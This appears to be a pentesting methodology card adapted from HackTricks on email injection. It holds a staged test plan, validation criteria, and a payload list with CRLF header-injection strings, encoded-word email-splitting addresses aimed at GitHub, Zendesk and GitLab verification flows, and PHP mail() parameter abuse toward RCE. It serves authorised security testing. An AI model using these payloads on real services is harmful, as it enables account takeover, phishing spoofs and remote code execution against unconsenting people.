# Email Injections

`pentesting-web/email-injections.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/email-injections.md)

> Injecting headers/recipients into application-sent mail and abusing email-name parsing — adds Cc/Bcc/To/Subject, exploits PHP mail() 5th param for RCE, and splits the email atom to redirect verification mail for account takeover.

## Fire when you see (fingerprints)
- Forms whose input lands in a sent email: contact, feedback, password reset, verification, invite, name fields
- Inputs reflected into email headers (From/To/Subject/Cc/Bcc)
- PHP backend using mail() with an attacker-influenced 5th parameter ($additional_parameters)
- Signup/verification flows that let you register arbitrary-domain emails (GitHub, GitLab, Cloudflare Zero Trust, Salesforce)
- SSO providers that allow XSS payloads or unverified emails in the email address
- Joomla (Punycode <style tag injection -> CSS CSRF-token exfiltration)
- AWS SES sending (Hard Bounce Rate ~10% threshold)


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* find a flow where attacker input lands in app-sent mail — contact/feedback/password-reset/verification/invite/name field · *expect:* the mail reaches a mailbox you control and you can see which fields reflect into headers/body · *→* pass: P1 · fail: no app-sent mail reaches a controlled sink, stop.
- [P0.2] two controlled inboxes (attacker + victim, both yours); proxy on; baseline a clean submission and save the full received message incl. raw headers.

**P1 · Surface mapping**
- [P1.1] enumerate each parameter that reaches a mail header (from/sender, display-name, subject, any reflected field) vs the body.
- [P1.2] identify the sink type: PHP `mail()` (does input reach `$additional_parameters`, sanitized only by `escapeshellcmd`?), an SMTP library, or a provider (SES/Sendgrid); flag signup flows accepting arbitrary-domain emails and SSO providers that pass through unverified emails.

**P2 · Detection probes**
- [P2.1] *trigger:* input reaches a header · *do:* CRLF after sender — `From:...%0ACc:<your-2nd-inbox>` (Payloads) · *expect:* the injected Cc/Bcc recipient actually receives the mail · *→* pass: P3 · fail: P2.2. · floor: ONE controlled address — no recipient lists, no mass-send.
- [P2.2] *do:* double line-feed `%0A%0A<marker>` to spill into body (Payloads) · *expect:* your marker renders as body, original body displaced · *→* pass: P3 · fail: P2.3.
- [P2.3] *trigger:* registration/verification · *do:* submit encoded-word / plus-tag / parenthesized-comment / bracketed-IP name forms (Payloads) and watch which address the verify mail actually reaches · *expect:* mail routes to an address differing from the displayed registered address · *→* pass: P3 · fail: P2.4.
- [P2.4] *trigger:* PHP `mail()` with attacker-controlled 5th param · *do:* inject a benign extra sendmail parameter (NOT `-X`/file-write or `-C`) and compare behaviour · *expect:* param survives `escapeshellcmd` (accepted-vs-stripped delta) · *→* pass: P4.2 · fail: next. · floor: prove param acceptance only — do NOT fire a file-write/RCE sendmail option here.

**P3 · Confirmation**
- [P3.1] *do:* baseline submission vs one-CRLF-changed submission, raw headers compared · *expect:* the extra header present in the received message in the injected case, absent in baseline · *→* pass: P4.

**P4 · Exploitation ladder**
- [P4.1] *do:* header-injection impact — add `Reply-To:<your inbox>` to capture auto-replies, or rewrite Subject/body for phishing-grade content-spoof · *expect:* reply/content lands under your control · *→* pass: P5. · floor: your inboxes only.
- [P4.2] *do:* `mail()` 5th-param escalation toward file-leak/RCE (exploitbox Pwning-PHP-Mail technique, MTA-dependent) — benign proof: write one `/tmp/<uniq>` marker or read one non-sensitive file · *expect:* marker/contents prove the command/file primitive · *→* pass: P5. · floor: operator-fires; benign only; no destructive sendmail options.

**P5 · Escalation & chaining**
- [P5.1] *do:* verification-mail redirect → ATO — register a victim-domain address while encoded-word splitting (Payloads: GitHub/Zendesk/GitLab forms) routes the verify link to YOUR inbox; complete verification · *expect:* you hold a verified account for an address you shouldn't control · *→* ATO ceiling. · floor: the 'victim' address must resolve to a mailbox you control (own/in-scope test domain); never a real third party's domain; stop at one account.
- [P5.2] *do:* SSO unverified-email trust — at a provider that allows unverified emails (per card), create the account and present it to a relying app that trusts the flag · *expect:* access to the relying app's account keyed on that email · *→* ATO on the relying service. · floor: controlled relying account only.
- [P5.3] chain to content-spoofing-text-injection (Related) via body/subject rewrite; Punycode `<style` → Joomla CSS token exfil only if Joomla + token present in mail. Pivot: HTML-rendering mail client + reflected markup.

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture the full raw received message (baseline + injected), the changed variable, which inbox received it, both-inbox screenshots/HAR; run the 8-gate. Severity = demonstrated ceiling: header-add/content-spoof (Low/Med) vs verification-redirect ATO proven (High/Critical) vs `mail()` RCE (Critical). Never claim ATO without the verified-account screenshot. · floor: AWS SES Hard-Bounce abuse is reference-only — do not trigger bounces at scale.

**P7 · Write-back**
- record confirmed / refuted / blocked-by-control (app strips CRLF, provider rejects encoded-word, verified-flag honored) + evidence ref to this card's Live results and engagement memory; refutations first-class.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** a clean-context validator replays a clean baseline vs one changed submission and observes, in the FULL raw message received at the operator's OWN controlled inbox: (header rung) the injected `Cc`/`Bcc`/`To`/`Subject`/`Reply-To` line landing as a real header / the marker recipient actually receiving the mail, present only under injection; (body rung) `%0A%0A<marker>` rendering the marker as the body; (atom-split rung) the verification mail routing to a DIFFERENT mailbox than the displayed registered address; (mail() rung) a benign extra sendmail parameter surviving `escapeshellcmd` (accepted-vs-stripped delta). The ATO ceiling is confirmed ONLY by a verified-account screenshot for an address the attacker shouldn't control. The received-message diff / verified account / marker is the oracle — "reads as phishing" is not.
- **Success shapes:** header injection via `%0A`/`%0D%0A` after the sender (`Cc`/`Bcc`/`To`/`Subject`/`Reply-To`); `%0A%0A` body overwrite; email-name parse reroutes — plus-tag (`john.doe+x@`), parenthesized-comment (`john.doe(x)@`), bracketed-IP (`@[127.0.0.1]`/`@[IPv6:…]`), encoded-word (`=?utf-8?q?=41=42=43?=` / iso-8859-1 / utf-7 / base64 `=?utf-8?b?QUJD?=`), provider-specific (GitHub `=40`/`=3e`/`=00`, Zendesk quoted `=22`, GitLab `_`-as-space), PHP-256 `chr()` overflow, Punycode (`xn--svg/-9x6`→`<svg/`) → `RCPT TO:<"collab@psres.net>collab"@example.com>`; SSO unverified-email trust (Salesforce) / SSO XSS-in-email; PHP `mail()` 5th-param extra sendmail option surviving `escapeshellcmd` (MTA-dependent: Sendmail/Postfix/Exim). A shape stripped by one app/MTA is not a negative for the others.
- **Benign proof (floor):** every recipient = the operator's OWN controlled inbox (one address, no recipient lists / mass-send); any ATO "victim" domain must resolve to a mailbox the operator controls (own / in-scope test domain), never a real third party; ATO = one verified-account screenshot then stop; mail() rung = one `/tmp/<uniq>` marker or one non-secret file / OOB token, NO destructive sendmail options (`-X` file-write, `-C` config); AWS SES Hard-Bounce abuse is reference-only (no bounce-at-scale).
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: header-add / content-spoof / Reply-To capture with no further impact = Low/Medium; a verification-redirect or SSO-unverified-email ATO actually demonstrated on a controlled account = High/Critical; PHP `mail()` 5th-param → file-read/RCE = Critical. Never claim ATO without the verified-account screenshot. The precondition (attacker controls the 5th param / provider passes an unverified email) is recorded separately.
- **Fallback:** header-injection + atom-splitting + mail()-param = clean deterministic oracle (raw received-message header-line/recipient diff; verified-account state for ATO; marker/OOB for the mail() primitive). The content-spoof "reads as genuine" sub-rung has no clean oracle → LLM-judge on the raw rendered mail + request only, flagged judge-confirmed.

**Dedup:** mixed · collapse-by-root-cause for a shared mail-builder/header-writer that fails to CRLF-sanitize (one fix → count of fields/callers); per-input for each distinct verification/registration flow whose email-name parse redirects the verify mail (ATO) and each PHP `mail()` 5th-param sink (RCE) — each its own fix (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Inject CRLF (%0A / %0D%0A) after the sender argument and observe extra recipients/headers landing
- Inject double line feed (%0A%0A) to overwrite the email body
- Test email-name normalization: john.doe+tag@ , john.doe(comment)@ , john.doe@[127.0.0.1] forms
- Fuzz encoded-word email splitting (=?utf-8?q?...?=) to see which address the verification mail actually reaches
- For PHP mail(): check if you control $additional_parameters (passed to sendmail cmdline, sanitized only by escapeshellcmd)


## Exploitation
- Header injection via CRLF after sender: add Cc/Bcc (mass-send), add To (copy attacker), add/replace Subject, rewrite body
- PHP mail() 5th-parameter abuse: inject extra sendmail parameters; depending on MTA (Sendmail/Postfix/Exim) leak files or achieve RCE (exploitbox Pwning PHP Mail paper)
- Email-atom splitting via encoded words to make verification mail go to attacker-chosen address while registering victim-domain address -> access victim company resources
- PHP 256 overflow in chr() to smuggle @ etc. into email names
- SSO XSS: register provider email containing XSS payload, login to a service that doesn't sanitize the email -> XSS
- SSO ATO: create unverified-email account at a provider (Salesforce) then login to a service that trusts the provider -> access any account
- Reply-To abuse: From: company.com + Reply-To: attacker.com to capture automatic replies
- Punycode -> inject <style into Joomla -> CSS-based CSRF token exfiltration


## Escalation
- Verification-mail redirect -> account takeover / access to sensitive victim-company locations
- mail() parameter injection -> local file read -> RCE
- SSO unverified-email trust -> takeover of any account on the relying service
- Reply-To capture -> interception of internal auto-reply content


## Bypasses
- Email whitelist/allowlist bypass via encoded-word and quoted forms (see video-referenced figures)
- Plus-tag, parenthesized-comment, and bracketed-IP forms that normalize to a trusted base address
- PHP 256 chr() overflow and Punycode to smuggle metacharacters past name validation


## Payloads
```
From:sender@domain.com%0ACc:recipient@domain.co,%0ABcc:recipient1@domain.com
From:sender@domain.com%0ATo:attacker@domain.com
From:sender@domain.com%0ASubject:This is%20Fake%20Subject
From:sender@domain.com%0A%0AMy%20New%20Fake%20Message. (body overwrite)
Ignored-parts: john.doe+intigriti@example.com , john.doe(intigriti)@example.com -> john.doe@example.com
IP domains: john.doe@[127.0.0.1] , john.doe@[IPv6:2001:db8::1]
Encoded-word: =?utf-8?q?=41=42=43?=hi@example.com -> ABChi@example.com (also iso-8859-1, utf-7, base64 =?utf-8?b?QUJD?=)
GitHub: =?x?q?collab=40psres.net=3e=00?=foo@example.com (=40 @, =3e >, =00 null -> mails collab@psres.net)
Zendesk: "=?x?q?collab=22=40psres.net=3e=00==3c22x?="@example.com
GitLab: =?x?q?collab=40psres.net_?=foo@example.com (underscore as space)
Punycode: x@xn--svg/-9x6 -> x@<svg/
Target injection shape: RCPT TO:<"collab@psres.net>collab"@example.com>
```


## Tools
- Burp Suite Turbo Intruder script to fuzz email-format splitting combinations (ships with likely-working combos)
- Hackvertor Burp extension to craft email-splitting attacks


## Notes
- sendmail interface varies by MTA (Sendmail/Postfix/Exim) — available abuse options differ by installed binary
- AWS SES Hard Bounce Rate ~10% can suspend sending — relevant to bounce-based abuse but also an availability/reputation concern
- Account-takeover note: a provider may flag whether an email was verified (Salesforce) — the relying app should honor that flag


## Diagrams to review (not in text)
- `../images/image (812).png` — Whitelist-bypass technique screenshot (from YouTube talk v=4ZsTKvfP1g0) — look for the specific allowlist-bypass email string/format shown; text does not restate it
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (812).png
- `../images/image (626).png` — Quotes-based email-injection technique screenshot (same talk) — look for the quoted local-part email format demonstrated; not restated in prose
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (626).png
- `../images/image (1131).png` — 'Other vulns' screenshot (same talk) — look for the additional email-related vuln/technique depicted; not described in text
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (1131).png


## Related
- content-spoofing-text-injection.md (text/HTML injection into sent mail)
- PortSwigger research: Splitting the email atom

